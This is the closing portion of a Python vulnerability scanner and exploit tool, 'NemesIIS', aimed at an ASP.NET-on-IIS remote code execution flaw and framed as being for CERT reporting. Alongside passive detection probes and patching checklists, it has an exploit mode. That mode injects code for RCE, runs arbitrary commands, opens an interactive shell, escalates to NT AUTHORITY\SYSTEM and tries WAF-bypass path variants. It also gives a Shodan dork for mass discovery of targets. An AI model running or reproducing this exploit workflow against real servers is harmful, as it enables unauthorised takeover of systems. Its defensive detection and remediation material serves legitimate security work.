    <li><strong>T1</strong> HTTP header inspection: Server, X-Powered-By, X-AspNet-Version, X-AspNetMvc-Version</li>
    <li><strong>T2</strong> Cookie inspection: ASP.NET_SessionId, .ASPXAUTH (name only, not values)</li>
    <li><strong>T3</strong> Response body scan: __VIEWSTATE, NEMESIIS-RCE marker</li>
    <li><strong>T4</strong> /aspnet_client/system_web/&lt;folder&gt;/ probe — CLR version + webshell drop zone</li>
    <li><strong>T5</strong> Error-page version extraction — /a"b.aspx triggers detailed ASP.NET error</li>
    <li><strong>T6</strong> ScriptResource.axd / WebResource.axd handler probes</li>
    <li><strong>T7</strong> Patch probe: /(X(A))/&lt;260×s&gt;U+2028&lt;rand&gt;.aspx — PATCHED returns HTTP 400 ≤16 bytes</li>
    <li><strong>T8</strong> Build classification: detected version vs MSRC FIXED_BUILDS (4.7:4152.0, 4.8:4813.0, 4.8.1:9366.0)</li>
    <li><strong>T9</strong> Webshell drop zone probes: /App_Start/ /Config/ — Huntress-confirmed NemesIIS webshell persistence paths; hunt for <code>_vti_&lt;6hex&gt;.aspx</code> if reachable</li>
    <li><strong>T10</strong> WinSxS traversal path probe — PoC-equivalent URL structure, NO payload injection.
      Sends WinSxS component name URL paths (same as CVE-2026-142748 PoC) without VB.NET/C# code.
      <strong>PATCHED</strong>: HTTP 400 ≤16 bytes (IIS rejects path at request-validation level before ASP.NET) |
      <strong>ACTIVE</strong>: HTTP 200/500 on specific paths where canary gets 404 (traversal resolves — NOT patched) |
      <strong>NOT_FOUND</strong>: HTTP 404 (IIS accepted request — NOT patched — component absent on this server) |
      <strong>WAF_BLOCKED</strong>: HTTP 403/large 400 (WAF intercepts WinSxS-pattern URLs) |
      <strong>CATCHALL</strong>: all paths same status as canary (inconclusive)</li>
  </ul>
  <p style="margin-top:8px"><strong>Related CVEs:</strong>
    CVE-2026-145705 (iis2bleed — machineKey leak; Dec cumulative update) &nbsp;|&nbsp;
    CVE-2026-105519 (IIS Forms Auth bypass; separate out-of-band update — if .ASPXAUTH detected above)
  </p>
  <p style="margin-top:4px">No exploit payloads. No VB.NET/C# code injection. T10 sends WinSxS path structures only (detection-equivalent to PoC). Authorized use only.</p>
</div>

</div><!-- /content -->

<div class="footer">
  <strong>DISCLAIMER:</strong> Detection analysis only — no exploit payloads, no code injection. T10 WinSxS traversal probe uses PoC path structures without VB.NET/C# payload. "HIGH RISK" = vulnerable technology stack detected.
  Actual exploitability requires server-side verification. Authorised use only. &nbsp;|&nbsp;
  CVE record: <a href="https://www.cve.org/CVERecord?id={CVE_ID}">{CVE_ID}</a> &nbsp;|&nbsp;
  Advisory: <a href="https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet">Huntress NemesIIS</a> &nbsp;|&nbsp;
  Generated by NemesIIS v{VERSION} / {DEVELOPER}
</div>

</body>
</html>"""

    with open(path, "w", encoding="utf-8") as fh:
        fh.write(html)


# ─── Scan cache ───────────────────────────────────────────────────────────────
# Stores detection results per URL so --exploit/--shell skips re-scanning.
# File: .nemesiis_cache.json in the working directory.

_CACHE_FILE     = ".nemesiis_cache.json"
_CACHE_TTL_SECS = 24 * 3600   # 24 hours default


def _cache_load(path: str = _CACHE_FILE) -> dict:
    try:
        with open(path, encoding="utf-8") as fh:
            return json.load(fh)
    except (FileNotFoundError, json.JSONDecodeError):
        return {}


def _cache_save(cache: dict, path: str = _CACHE_FILE) -> None:
    try:
        with open(path, "w", encoding="utf-8") as fh:
            json.dump(cache, fh, indent=2)
    except OSError:
        pass


def _cache_get(cache: dict, url: str, ttl: int = _CACHE_TTL_SECS) -> dict | None:
    entry = cache.get(url)
    if not entry:
        return None
    try:
        age = (datetime.now() - datetime.fromisoformat(entry["scanned_at"])).total_seconds()
        if age > ttl:
            return None
    except (KeyError, ValueError):
        return None
    return entry.get("result")


def _cache_put(cache: dict, url: str, result: dict) -> None:
    cache[url] = {
        "scanned_at": datetime.now().isoformat(timespec="seconds"),
        "result": result,
    }


# ─── Entry point ──────────────────────────────────────────────────────────────

def main() -> None:
    parser = argparse.ArgumentParser(
        prog        = "nemesiis_check.py",
        description = textwrap.dedent(f"""\
            NemesIIS v{VERSION}
            {CVE_ID} — Pre-auth RCE in Classic ASP.NET on IIS
            CVSS 9.8 Critical | CISA KEV | EPSS 0.99 | Wormable

            T1–T9 passive detection + T10 WinSxS traversal probe (no payload injection).
            Developed by {DEVELOPER} for CERT reporting.
        """),
        formatter_class = argparse.RawDescriptionHelpFormatter,
        epilog = textwrap.dedent(f"""\
            ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
            DETECTION TECHNIQUES (no exploit payloads, no code injection):
              T1  HTTP headers     Server, X-Powered-By, X-AspNet-Version
              T2  Cookie names     ASP.NET_SessionId, .ASPXAUTH
              T3  Body scan        __VIEWSTATE, NEMESIIS-RCE / NEMESIIS-CMD-* markers
              T4  aspnet_client    CLR version probe + webshell drop zone
              T5  Error page       /a"b.aspx version extraction
              T6  .axd handlers    ScriptResource/WebResource handler probe
              T7  Patch probe      /(X(A))/260s+U+2028+rand.aspx
                                   PATCHED = HTTP 400 ≤16 bytes
              T8  Build classify   Exact build vs MSRC FIXED_BUILDS
              T9  Drop zones       /App_Start/ /Config/ — Huntress-confirmed
                                   webshell persistence paths (_vti_<6hex>.aspx)
             T10  WinSxS traversal PoC-equivalent path probe (NO payload injection)
                                   /(X(A))/<pad>/...×8/Windows/WinSxS/<comp>/<page>
                                   Exact path structure from CVE-2026-142748 PoC,
                                   without VB.NET/C# code injection.
                                   25 priority (live/confirmed) + 31 extended comps
                                   from NemesIIS-CVE-2026-142748 winsxs.txt.
                                   --winsxs-file <file> overrides built-in list.
                                   PATCHED  = HTTP 400 bare (IIS-level rejection)
                                   ACTIVE   = 200/500 (traversal resolves path)
                                   NOT_FOUND= 404 (IIS accepted path — NOT patched)
                                   WAF      = 403/large 400 (WAF blocks WinSxS paths)
                                   CATCHALL = all responses match canary (inconclusive)

            EXPLOIT MODE (AUTHORISED TARGETS ONLY — written permission required):
              --exploit / -e    Confirm RCE via VB.NET X-Marker injection (no user cmd)
              --cmd COMMAND     Run command on first exploitable HIGH target
              --shell           Interactive shell on first exploitable HIGH target
              --system          Escalate to NT AUTHORITY\SYSTEM (auto-detects method)
              --waf-bypass      Try case/backslash/combo path variants (WAF evasion)
              --arch ARCH       Filter component list: x86 / amd64 / arm64 / all
              --fast            Only try top 6 priority WinSxS components (faster)
              --exploit-mode    header (clean X-Marker; default) or body (stdout)
              --proxy URL       Proxy for exploit requests (e.g. http://127.0.0.1:8080)

            RELATED CVES (apply BOTH patches):
              CVE-2026-142748  NemesIIS — Dec 8 .NET Framework security update
              CVE-2026-145705  iis2bleed — machineKey leak; Dec cumulative update
              CVE-2026-105519  IIS Forms Auth bypass; separate out-of-band update
                               (requires Forms Auth + config-based access restrictions)

            RISK LEVELS:
              [☠] COMPROMISED   Active NemesIIS PoC marker in response
              [!] HIGH          IIS + Classic ASP.NET confirmed
              [~] LOW           IIS confirmed, no ASP.NET signals
              [✓] SAFE          Not running IIS
              [?] UNKNOWN       Unreachable / TLS error / timeout

            PATCH STATUS:
              PATCHED           400 ≤16 bytes OR build ≥ MSRC fixed build
              UNPATCHED         Build < MSRC fixed build (version-verified)
              WAF BLOCKED       403 or large 400 — WAF intercepted probe
              NOT DETECTED      Server processed exploit-shaped path
              EOL_NO_PATCH      EOL version — no official patch exists
              UNKNOWN           Could not determine

            URL FILE FORMAT (one per line, # = comment):
              https://example.gov.lk
              another.gov.lk          ← https:// added automatically

            OUTPUT FILES:
              -o report.csv           CSV spreadsheet (Excel-ready)
              -j report.json          Machine-readable JSON
              -H report.html          HTML report with executive summary

            EXIT CODES:
              0   No HIGH or COMPROMISED targets found
              1   One or more HIGH/COMPROMISED targets found
              2   Fatal error (file not found, bad args)

            SHODAN DORK (for CERT mass discovery):
              "X-Powered-By: ASP.NET" country:"LK"

            REPORT TO SL-CERT: incidents@cert.gov.lk

            ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
            AUTHORISED USE ONLY. Use only on systems you own or have
            written authorisation to test.
            ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
        """),
    )

    # ── Target input (file or single URL) ────────────────────────────────────
    tgt_grp = parser.add_mutually_exclusive_group(required=True)
    tgt_grp.add_argument(
        "-f", "--file", metavar="URLS.TXT",
        help="Text file with target URLs (one per line, # = comment)")
    tgt_grp.add_argument(
        "-t", "--target", metavar="URL",
        help="Single target URL (e.g. https://example.gov.lk)")

    # ── Output ────────────────────────────────────────────────────────────────
    out_grp = parser.add_argument_group("output files")
    out_grp.add_argument(
        "-o", "--csv", metavar="FILE.CSV",
        help="Write CSV report (Excel-compatible)")
    out_grp.add_argument(
        "-j", "--json", metavar="FILE.JSON",
        help="Write JSON report (machine-readable)")
    out_grp.add_argument(
        "-H", "--html", metavar="FILE.HTML",
        help="Write HTML report with executive summary (for CERT briefings)")

    # ── Scan tuning ───────────────────────────────────────────────────────────
    scan_grp = parser.add_argument_group("scan tuning")
    scan_grp.add_argument(
        "--threads", type=int, default=10, metavar="N",
        help="Concurrent threads (default: 10)")
    scan_grp.add_argument(
        "--timeout", type=int, default=12, metavar="SEC",
        help="Per-request timeout seconds (default: 12)")
    scan_grp.add_argument(
        "--retries", type=int, default=2, metavar="N",
        help="Retries on transient errors (default: 2)")
    scan_grp.add_argument(
        "--no-deep", action="store_true",
        help="Skip deep fingerprinting (T4/T5/T6 — faster, less accurate)")
    scan_grp.add_argument(
        "--no-patch-probe", action="store_true",
        help="Skip T7 patch probe (cookieless+U+2028 check)")
    scan_grp.add_argument(
        "--no-winsxs-probe", action="store_true",
        help="Skip T10 WinSxS traversal probe (PoC-equivalent path check, no payload)")
    scan_grp.add_argument(
        "--winsxs-file", metavar="FILE",
        help="Custom WinSxS component list file (NemesIIS-CVE-2026-142748 winsxs.txt format). "
             "Overrides built-in component list for T10. One component name per line, # = comment.")

    # ── Exploit / RCE confirmation ────────────────────────────────────────────
    # AUTHORISED USE ONLY — requires written permission for every target.
    exploit_grp = parser.add_argument_group(
        "exploit (AUTHORISED TARGETS ONLY — written permission required)")
    exploit_grp.add_argument(
        "--exploit", "-e", action="store_true",
        help="Confirm RCE via VB.NET header marker (no user command run)")
    exploit_grp.add_argument(
        "--cmd", metavar="COMMAND",
        help="Run command on exploitable target after exploit check (single-target only)")
    exploit_grp.add_argument(
        "--shell", action="store_true",
        help="Open interactive command shell on exploitable target (single-target only)")
    exploit_grp.add_argument(
        "--system", action="store_true",
        help="Attempt privilege escalation to NT AUTHORITY\\SYSTEM after exploit "
             "(auto-detects method: SeImpersonatePrivilege, service creation, etc.)")
    exploit_grp.add_argument(
        "--waf-bypass", action="store_true",
        help="Try WAF bypass path variants: case-alternation, backslash, combo (slower)")
    exploit_grp.add_argument(
        "--arch", choices=["x86", "amd64", "arm64", "all"], default="all",
        help="Filter WinSxS component list by CPU architecture (default: all)")
    exploit_grp.add_argument(
        "--fast", action="store_true",
        help="Fast mode: try only top 6 priority WinSxS components for exploit")
    exploit_grp.add_argument(
        "--exploit-mode", choices=["header", "body"], default="header",
        dest="exploit_mode",
        help="Exploit output mode: header (X-Marker, clean; default) or body (WScript stdout)")
    exploit_grp.add_argument(
        "--lang", choices=["vb", "cs", "auto"], default="auto",
        help="ASP.NET payload language: vb (VB.NET), cs (C#), auto (VB first → C# on 500; default)")
    exploit_grp.add_argument(
        "--proxy", metavar="URL",
        help="HTTP/HTTPS proxy for exploit requests (e.g. http://127.0.0.1:8080)")

    # ── Cache ─────────────────────────────────────────────────────────────────
    cache_grp = parser.add_argument_group("cache")
    cache_grp.add_argument(
        "--no-cache", action="store_true",
        help="Ignore cached results and force a fresh scan for every target")
    cache_grp.add_argument(
        "--cache-ttl", type=int, default=24, metavar="HOURS",
        help="Cache TTL in hours (default: 24). Cached results older than this are ignored.")
    cache_grp.add_argument(
        "--clear-cache", action="store_true",
        help="Delete the scan cache file and exit")

    # ── Display ───────────────────────────────────────────────────────────────
    disp_grp = parser.add_argument_group("display")
    disp_grp.add_argument(
        "--high-only", action="store_true",
        help="Print only HIGH and COMPROMISED results (suppress SAFE/LOW/UNKNOWN)")
    disp_grp.add_argument(
        "--no-color", action="store_true",
        help="Disable ANSI colours (for plain-text logs)")
    disp_grp.add_argument(
        "--version", action="version",
        version=f"NemesIIS v{VERSION} — {CVE_ID}")

    args = parser.parse_args()

    if not args.no_color:
        print(BANNER)

    urls: list = []

    if args.target:
        # Single URL supplied directly with -t / --target
        u = args.target.strip()
        if not u.startswith(("http://", "https://")):
            u = "https://" + u
        urls.append(u)
    else:
        try:
            # utf-8-sig strips BOM automatically (Windows editors often add one)
            with open(args.file, encoding="utf-8-sig", errors="replace") as fh:
                lines = fh.readlines()
        except FileNotFoundError:
            sys.exit(f"[!] File not found: {args.file}")

        for raw in lines:
            u = raw.strip().lstrip("﻿")   # strip BOM if utf-8-sig missed it
            if not u or u.startswith("#"):
                continue
            if not u.startswith(("http://", "https://")):
                u = "https://" + u
            urls.append(u)

        if not urls:
            sys.exit("[!] No valid URLs found in input file.")

    # When any exploit flag is active, suppress detection output entirely
    exploit_active = (getattr(args, "exploit", False)
                      or getattr(args, "cmd", None)
                      or getattr(args, "shell", False)
                      or getattr(args, "system", False))

    deep         = not args.no_deep
    patch_probe  = not args.no_patch_probe
    winsxs_probe = not args.no_winsxs_probe

    # Load custom WinSxS component file if supplied
    winsxs_extra: list | None = None
    if getattr(args, "winsxs_file", None):
        winsxs_extra = _load_winsxs_file(args.winsxs_file)
        if not winsxs_extra:
            print(f"[!] --winsxs-file: no valid entries loaded from {args.winsxs_file!r}",
                  file=sys.stderr)

    # ── Cache setup ───────────────────────────────────────────────────────────
    no_cache  = getattr(args, "no_cache", False)
    cache_ttl = getattr(args, "cache_ttl", 24) * 3600

    if getattr(args, "clear_cache", False):
        import os
        try:
            os.remove(_CACHE_FILE)
            print(f"[✓] Cache cleared: {_CACHE_FILE}")
        except FileNotFoundError:
            print(f"[~] No cache file found ({_CACHE_FILE})")
        sys.exit(0)

    scan_cache = {} if no_cache else _cache_load()

    # Split URLs: hits served from cache, misses go to scan_all
    cached_results: list = []
    urls_to_scan:   list = []
    for u in urls:
        hit = _cache_get(scan_cache, u, cache_ttl)
        if hit is not None:
            cached_results.append(hit)
        else:
            urls_to_scan.append(u)

    bld = "" if args.no_color else BOLD
    rst = "" if args.no_color else RESET
    scan_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    t_start   = time.monotonic()

    if not exploit_active:
        cache_hits = len(cached_results)
        print(f"{bld}[*] Targets    : {len(urls)}  "
              f"(cached: {cache_hits}  |  to scan: {len(urls_to_scan)}){rst}")
        print(f"{bld}[*] CVE        : {CVE_ID} (CVSS 9.8 Critical — CISA KEV){rst}")
        print(f"{bld}[*] Threads    : {args.threads}  |  Timeout: {args.timeout}s  |  Retries: {args.retries}{rst}")
        deep_str = "ON (T4: aspnet_client, T5: error-page, T6: .axd)" if deep else "OFF"
        probe_str = "ON (T7: cookieless+U+2028 patch check)" if patch_probe else "OFF"
        if not winsxs_probe:
            winsxs_str = "OFF"
        elif winsxs_extra:
            winsxs_str = f"ON (T10: custom file — {len(winsxs_extra)} components)"
        else:
            winsxs_str = f"ON (T10: {len(_WINSXS_PRIORITY)} priority + {len(_WINSXS_EXTENDED)} extended components)"
        print(f"{bld}[*] Deep scan  : {deep_str}{rst}")
        print(f"{bld}[*] Patch probe: {probe_str}{rst}")
        print(f"{bld}[*] WinSxS T10 : {winsxs_str}{rst}")
        print(f"{bld}[*] Started    : {scan_time}{rst}")
        print("─" * 65)
        print()

    # Print cached results (detection mode only)
    for r in cached_results:
        r["_cached"] = True
        if not exploit_active:
            if args.high_only:
                if r["risk"] in ("HIGH", "COMPROMISED"):
                    print_result(r, args.no_color)
            else:
                print_result(r, args.no_color)

    # Scan only uncached URLs
    fresh_results: list = []
    if urls_to_scan:
        lock = Lock()
        fresh_results = scan_all(urls_to_scan, args.timeout, args.retries,
                                 args.threads, lock, args.no_color,
                                 deep=deep, patch_probe=patch_probe,
                                 winsxs_probe=winsxs_probe,
                                 winsxs_extra=winsxs_extra)
        # Cache fresh results
        for r in fresh_results:
            _cache_put(scan_cache, r["url"], r)
        _cache_save(scan_cache)

    results = cached_results + fresh_results
    elapsed = time.monotonic() - t_start
    counts  = {"COMPROMISED": 0, "HIGH": 0, "LOW": 0, "SAFE": 0, "UNKNOWN": 0}
    patch_counts = {"PATCHED": 0, "WAF_BLOCKED": 0, "NOT_DETECTED": 0,
                    "UNPATCHED_BUILD": 0, "UNKNOWN": 0}
    high_targets: list = []
    compromised_targets: list = []

    for r in results:
        risk = r["risk"]
        counts[risk] = counts.get(risk, 0) + 1
        ps  = r.get("patch_status")
        bps = r.get("build_patch_state")
        if ps:
            patch_counts[ps] = patch_counts.get(ps, 0) + 1
        if bps == "UNPATCHED":
            patch_counts["UNPATCHED_BUILD"] = patch_counts.get("UNPATCHED_BUILD", 0) + 1
        if risk == "COMPROMISED":
            compromised_targets.append(r["url"])
        if risk in ("HIGH", "COMPROMISED"):
            high_targets.append(r["url"])
        # Print fresh results (detection mode only)
        if not exploit_active and not r.get("_cached"):
            if args.high_only:
                if risk in ("HIGH", "COMPROMISED"):
                    print_result(r, args.no_color)
            else:
                print_result(r, args.no_color)

    # ── Summary (detection mode only) ────────────────────────────────────────
    if exploit_active:
        rd = "" if args.no_color else RED
        yl = "" if args.no_color else YELLOW
        gr = "" if args.no_color else GREEN
        cy = "" if args.no_color else CYAN
        # skip to exploit phase below
    else:
        rd = "" if args.no_color else RED
        yl = "" if args.no_color else YELLOW
        gr = "" if args.no_color else GREEN
        cy = "" if args.no_color else CYAN

    if not exploit_active:
        print("─" * 65)
        print(f"\n{bld}SCAN SUMMARY — {CVE_ID} (NemesIIS){rst}")
        elapsed_safe = elapsed if elapsed > 0 else 0.001
        print(f"  Scanned       : {len(urls)}  |  Elapsed: {elapsed:.1f}s  "
              f"({len(urls)/elapsed_safe:.1f} URLs/s)")
        if counts["COMPROMISED"]:
            print(f"  {rd}[☠] COMPROMISED : {counts['COMPROMISED']}  ← ACTIVE EXPLOITATION — ISOLATE NOW{rst}")
        print(f"  {rd}[!] HIGH       : {counts['HIGH']}  (IIS + ASP.NET confirmed){rst}")
        print(f"  {yl}[~] LOW        : {counts['LOW']}  (IIS detected, no ASP.NET headers){rst}")
        print(f"  {gr}[✓] SAFE       : {counts['SAFE']}  (not running IIS){rst}")
        print(f"  {cy}[?] UNKNOWN    : {counts['UNKNOWN']}  (unreachable / error){rst}")

        if any(patch_counts.values()):
            print(f"\n  Patch Status (HIGH-risk sites):")
            print(f"  {gr}  ✓ PATCHED           : {patch_counts.get('PATCHED', 0)}  (probe){rst}")
            if patch_counts.get("UNPATCHED_BUILD", 0):
                print(f"  {rd}  ✗ UNPATCHED (build) : {patch_counts['UNPATCHED_BUILD']}  ← build < MSRC fixed build{rst}")
            if patch_counts.get("NOT_DETECTED", 0):
                print(f"  {rd}  ✗ NOT DETECTED      : {patch_counts['NOT_DETECTED']}  ← verify with PoC IMMEDIATELY{rst}")
            if patch_counts.get("WAF_BLOCKED", 0):
                print(f"  {yl}  ~ WAF BLOCKED       : {patch_counts['WAF_BLOCKED']}  ← WAF ≠ patch — apply Dec 8 KB anyway{rst}")
            print(f"  {cy}  ? UNKNOWN           : {patch_counts.get('UNKNOWN', 0)}{rst}")

        if compromised_targets:
            print(f"\n{rd}{bld}☠  COMPROMISED — BEGIN INCIDENT RESPONSE IMMEDIATELY:{rst}")
            for t in compromised_targets:
                print(f"  {rd}☠ {t}{rst}")
            print(f"""
{rd}{bld}  Incident Response Checklist:{rst}
  1. Isolate the server from the network immediately
  2. Preserve IIS logs (C:\\inetpub\\logs\\), Event Viewer, all web content
  3. Hunt webshells: _vti_<6hex>.aspx in /aspnet_client/, /App_Start/, /Config/
  4. Check web.config + registry for stolen ASP.NET machineKey values
  5. Rotate ALL machineKeys on this AND any servers sharing the same machineKey
  6. Report to SL-CERT: incidents@cert.gov.lk IMMEDIATELY
""")

        if counts["HIGH"]:
            print(f"""
{rd}{bld}⚠  NEXT STEPS — HIGH RISK targets:{rst}
   1. Confirm .NET Framework version on each server (systeminfo / registry)
   2. Apply KB for {CVE_ID} (Dec 8 2026 .NET Framework security update)
   3. Also apply Dec cumulative update for CVE-2026-145705 (iis2bleed — machineKey leak)
   4. If Forms Auth in use: apply separate Windows out-of-band update for CVE-2026-105519
   5. REBOOT after patching — in-memory ASP.NET stays vulnerable until restart
   6. Hunt webshells: _vti_<6hex>.aspx in /aspnet_client/, /App_Start/, /Config/
   7. Rotate ASP.NET machineKey in web.config (confirmed exfiltrated in-wild via iis2bleed)
   8. Report to system owners and SL-CERT: incidents@cert.gov.lk
""")
            print(f"{bld}HIGH RISK TARGETS:{rst}")
            for t in high_targets:
                print(f"  {rd}→ {t}{rst}")
            print()

    # ── Exploit mode ─────────────────────────────────────────────────────────
    # Only runs if --exploit / --cmd / --shell is specified.
    # Requires a single-target file (or will iterate all HIGH targets).
    do_exploit = getattr(args, "exploit", False)
    do_cmd     = getattr(args, "cmd", None)
    do_shell   = getattr(args, "shell", False)
    do_system  = getattr(args, "system", False)
    waf_bypass = getattr(args, "waf_bypass", False)
    arch       = getattr(args, "arch", "all")
    fast       = getattr(args, "fast", False)
    exp_mode   = getattr(args, "exploit_mode", "header")
    proxy      = getattr(args, "proxy", None)
    exp_lang   = getattr(args, "lang", "auto")

    if do_exploit or do_cmd or do_shell:
        exploit_targets = [r["url"] for r in results
                           if r["risk"] in ("HIGH", "COMPROMISED")
                           or r.get("winsxs_status") == "ACTIVE"]
        if not exploit_targets:
            print(f"{yl}[~] Exploit mode: no HIGH/COMPROMISED targets detected — skipping.{rst}")
        else:
            if not exploit_active:
                # Only print the divider when in detection+exploit combined mode
                print(f"\n{bld}{'─' * 65}{rst}")
                print(f"{rd}{bld}EXPLOIT PHASE — CVE-2026-142748 RCE CONFIRMATION{rst}")
                print(f"{rd}  AUTHORISED USE ONLY. Written permission required for every target.{rst}")
                print(f"{bld}{'─' * 65}{rst}\n")

            # Build comp_list (fast = top-6 priority only)
            exp_comp_list: list | None = winsxs_extra
            if exp_comp_list is None:
                if fast:
                    exp_comp_list = list(_WINSXS_PRIORITY[:6])
                else:
                    exp_comp_list = list(_WINSXS_PRIORITY) + list(_WINSXS_EXTENDED)

            # Only shell/cmd on single target
            shell_target = exploit_targets[0] if (do_shell or do_cmd) else None

            for etgt in exploit_targets:
                print(f"{bld}[*] target     : {etgt}{rst}")
                er = exploit_check(etgt, args.timeout,
                                   comp_list=exp_comp_list,
                                   waf_bypass=waf_bypass,
                                   arch=arch,
                                   mode=exp_mode,
                                   proxy=proxy,
                                   lang=exp_lang)
                if er["exploited"]:
                    e_comp  = er["comp"]
                    e_page  = er.get("page", "default.aspx")
                    e_style = er["waf_style"]
                    e_lang  = er.get("lang", "vb")
                    print(f"{rd}{bld}[☠] RCE CONFIRMED{rst}")
                    print(f"[*] component  : {e_comp}")
                    print(f"[*] page       : {e_page}  |  waf-style: {e_style}  |  lang: {e_lang}")
                    if exp_mode == "header":
                        print(f"[*] X-Marker   : {er['marker']}")
                    else:
                        print(f"[*] check out  : {er['marker']}")

                    # ── SYSTEM escalation ────────────────────────────
                    pe_method = "none"
                    pe_ok     = False
                    if do_system:
                        print(f"\n{bld}[*] Checking privileges for SYSTEM escalation...{rst}")
                        pe = privesc_check(etgt, args.timeout,
                                           e_comp, e_style, e_page, proxy, e_lang)
                        print(f"[*] current user: {pe['current_user']}")
                        if pe["privileges"]:
                            print(f"[*] enabled privs: {', '.join(pe['privileges'][:8])}")
                        if pe.get("error"):
                            print(f"{yl}[!] privesc check error: {pe['error']}{rst}")
                        elif pe["method"] == "already_system":
                            print(f"{gr}[✓] Already running as NT AUTHORITY\\SYSTEM{rst}")
                            pe_ok     = True
                            pe_method = "already_system"
                        elif pe["can_escalate"]:
                            print(f"[*] escalation method: {pe['method']}")
                            print(f"[*] verifying SYSTEM access...")
                            verify = escalate_to_system(
                                etgt, "whoami", args.timeout,
                                e_comp, e_style, e_page, proxy, e_lang, pe["method"])
                            if (verify["success"]
                                    and "nt authority\\system" in verify["output"].lower()):
                                print(f"{rd}{bld}[☠] NT AUTHORITY\\SYSTEM — CONFIRMED{rst}")
                                pe_ok     = True
                                pe_method = pe["method"]
                            else:
                                print(f"{yl}[!] SYSTEM escalation failed: "
                                      f"{verify.get('error') or verify['output'][:80]}{rst}")
                                print(f"[*] Falling back to current user context")
                        else:
                            print(f"{yl}[!] No escalation path found — "
                                  f"running as {pe['current_user']}{rst}")
                        print()

                    if do_cmd and etgt == shell_target:
                        print(f"[*] command    : {do_cmd}")
                        if pe_ok and pe_method != "already_system":
                            er_sys = escalate_to_system(
                                etgt, do_cmd, args.timeout,
                                e_comp, e_style, e_page, proxy, e_lang, pe_method)
                            out = er_sys["output"] if er_sys["success"] else run_cmd(
                                etgt, do_cmd, args.timeout,
                                e_comp, e_style, e_page, proxy, lang=e_lang)
                        else:
                            out = run_cmd(etgt, do_cmd, args.timeout,
                                          e_comp, e_style, e_page, proxy,
                                          lang=er.get("lang", "vb"))
                        print(out)
                        print()

                    if do_shell and etgt == shell_target:
                        interactive_shell(etgt, args.timeout,
                                          e_comp, e_style, e_page, proxy,
                                          lang=e_lang,
                                          system_mode=pe_ok,
                                          system_method=pe_method)
                else:
                    print(f"{yl}[-] No RCE confirmed for {etgt} "
                          f"({len(exp_comp_list)} components tried){rst}")
                print()

    # ── File outputs ──────────────────────────────────────────────────────────
    if args.csv:
        write_csv(results, args.csv)
        print(f"[✓] CSV  saved → {args.csv}")
    if args.json:
        write_json(results, args.json)
        print(f"[✓] JSON saved → {args.json}")
    if args.html:
        write_html(results, args.html, scan_time, elapsed)
        print(f"[✓] HTML saved → {args.html}")

    if not exploit_active:
        print(f"\n[*] CVE record : https://www.cve.org/CVERecord?id={CVE_ID}")
        print(f"[*] Advisory   : https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet")
        print(f"[*] SL-CERT    : incidents@cert.gov.lk")

    sys.exit(0 if counts["HIGH"] == 0 and counts["COMPROMISED"] == 0 else 1)


if __name__ == "__main__":
    main()
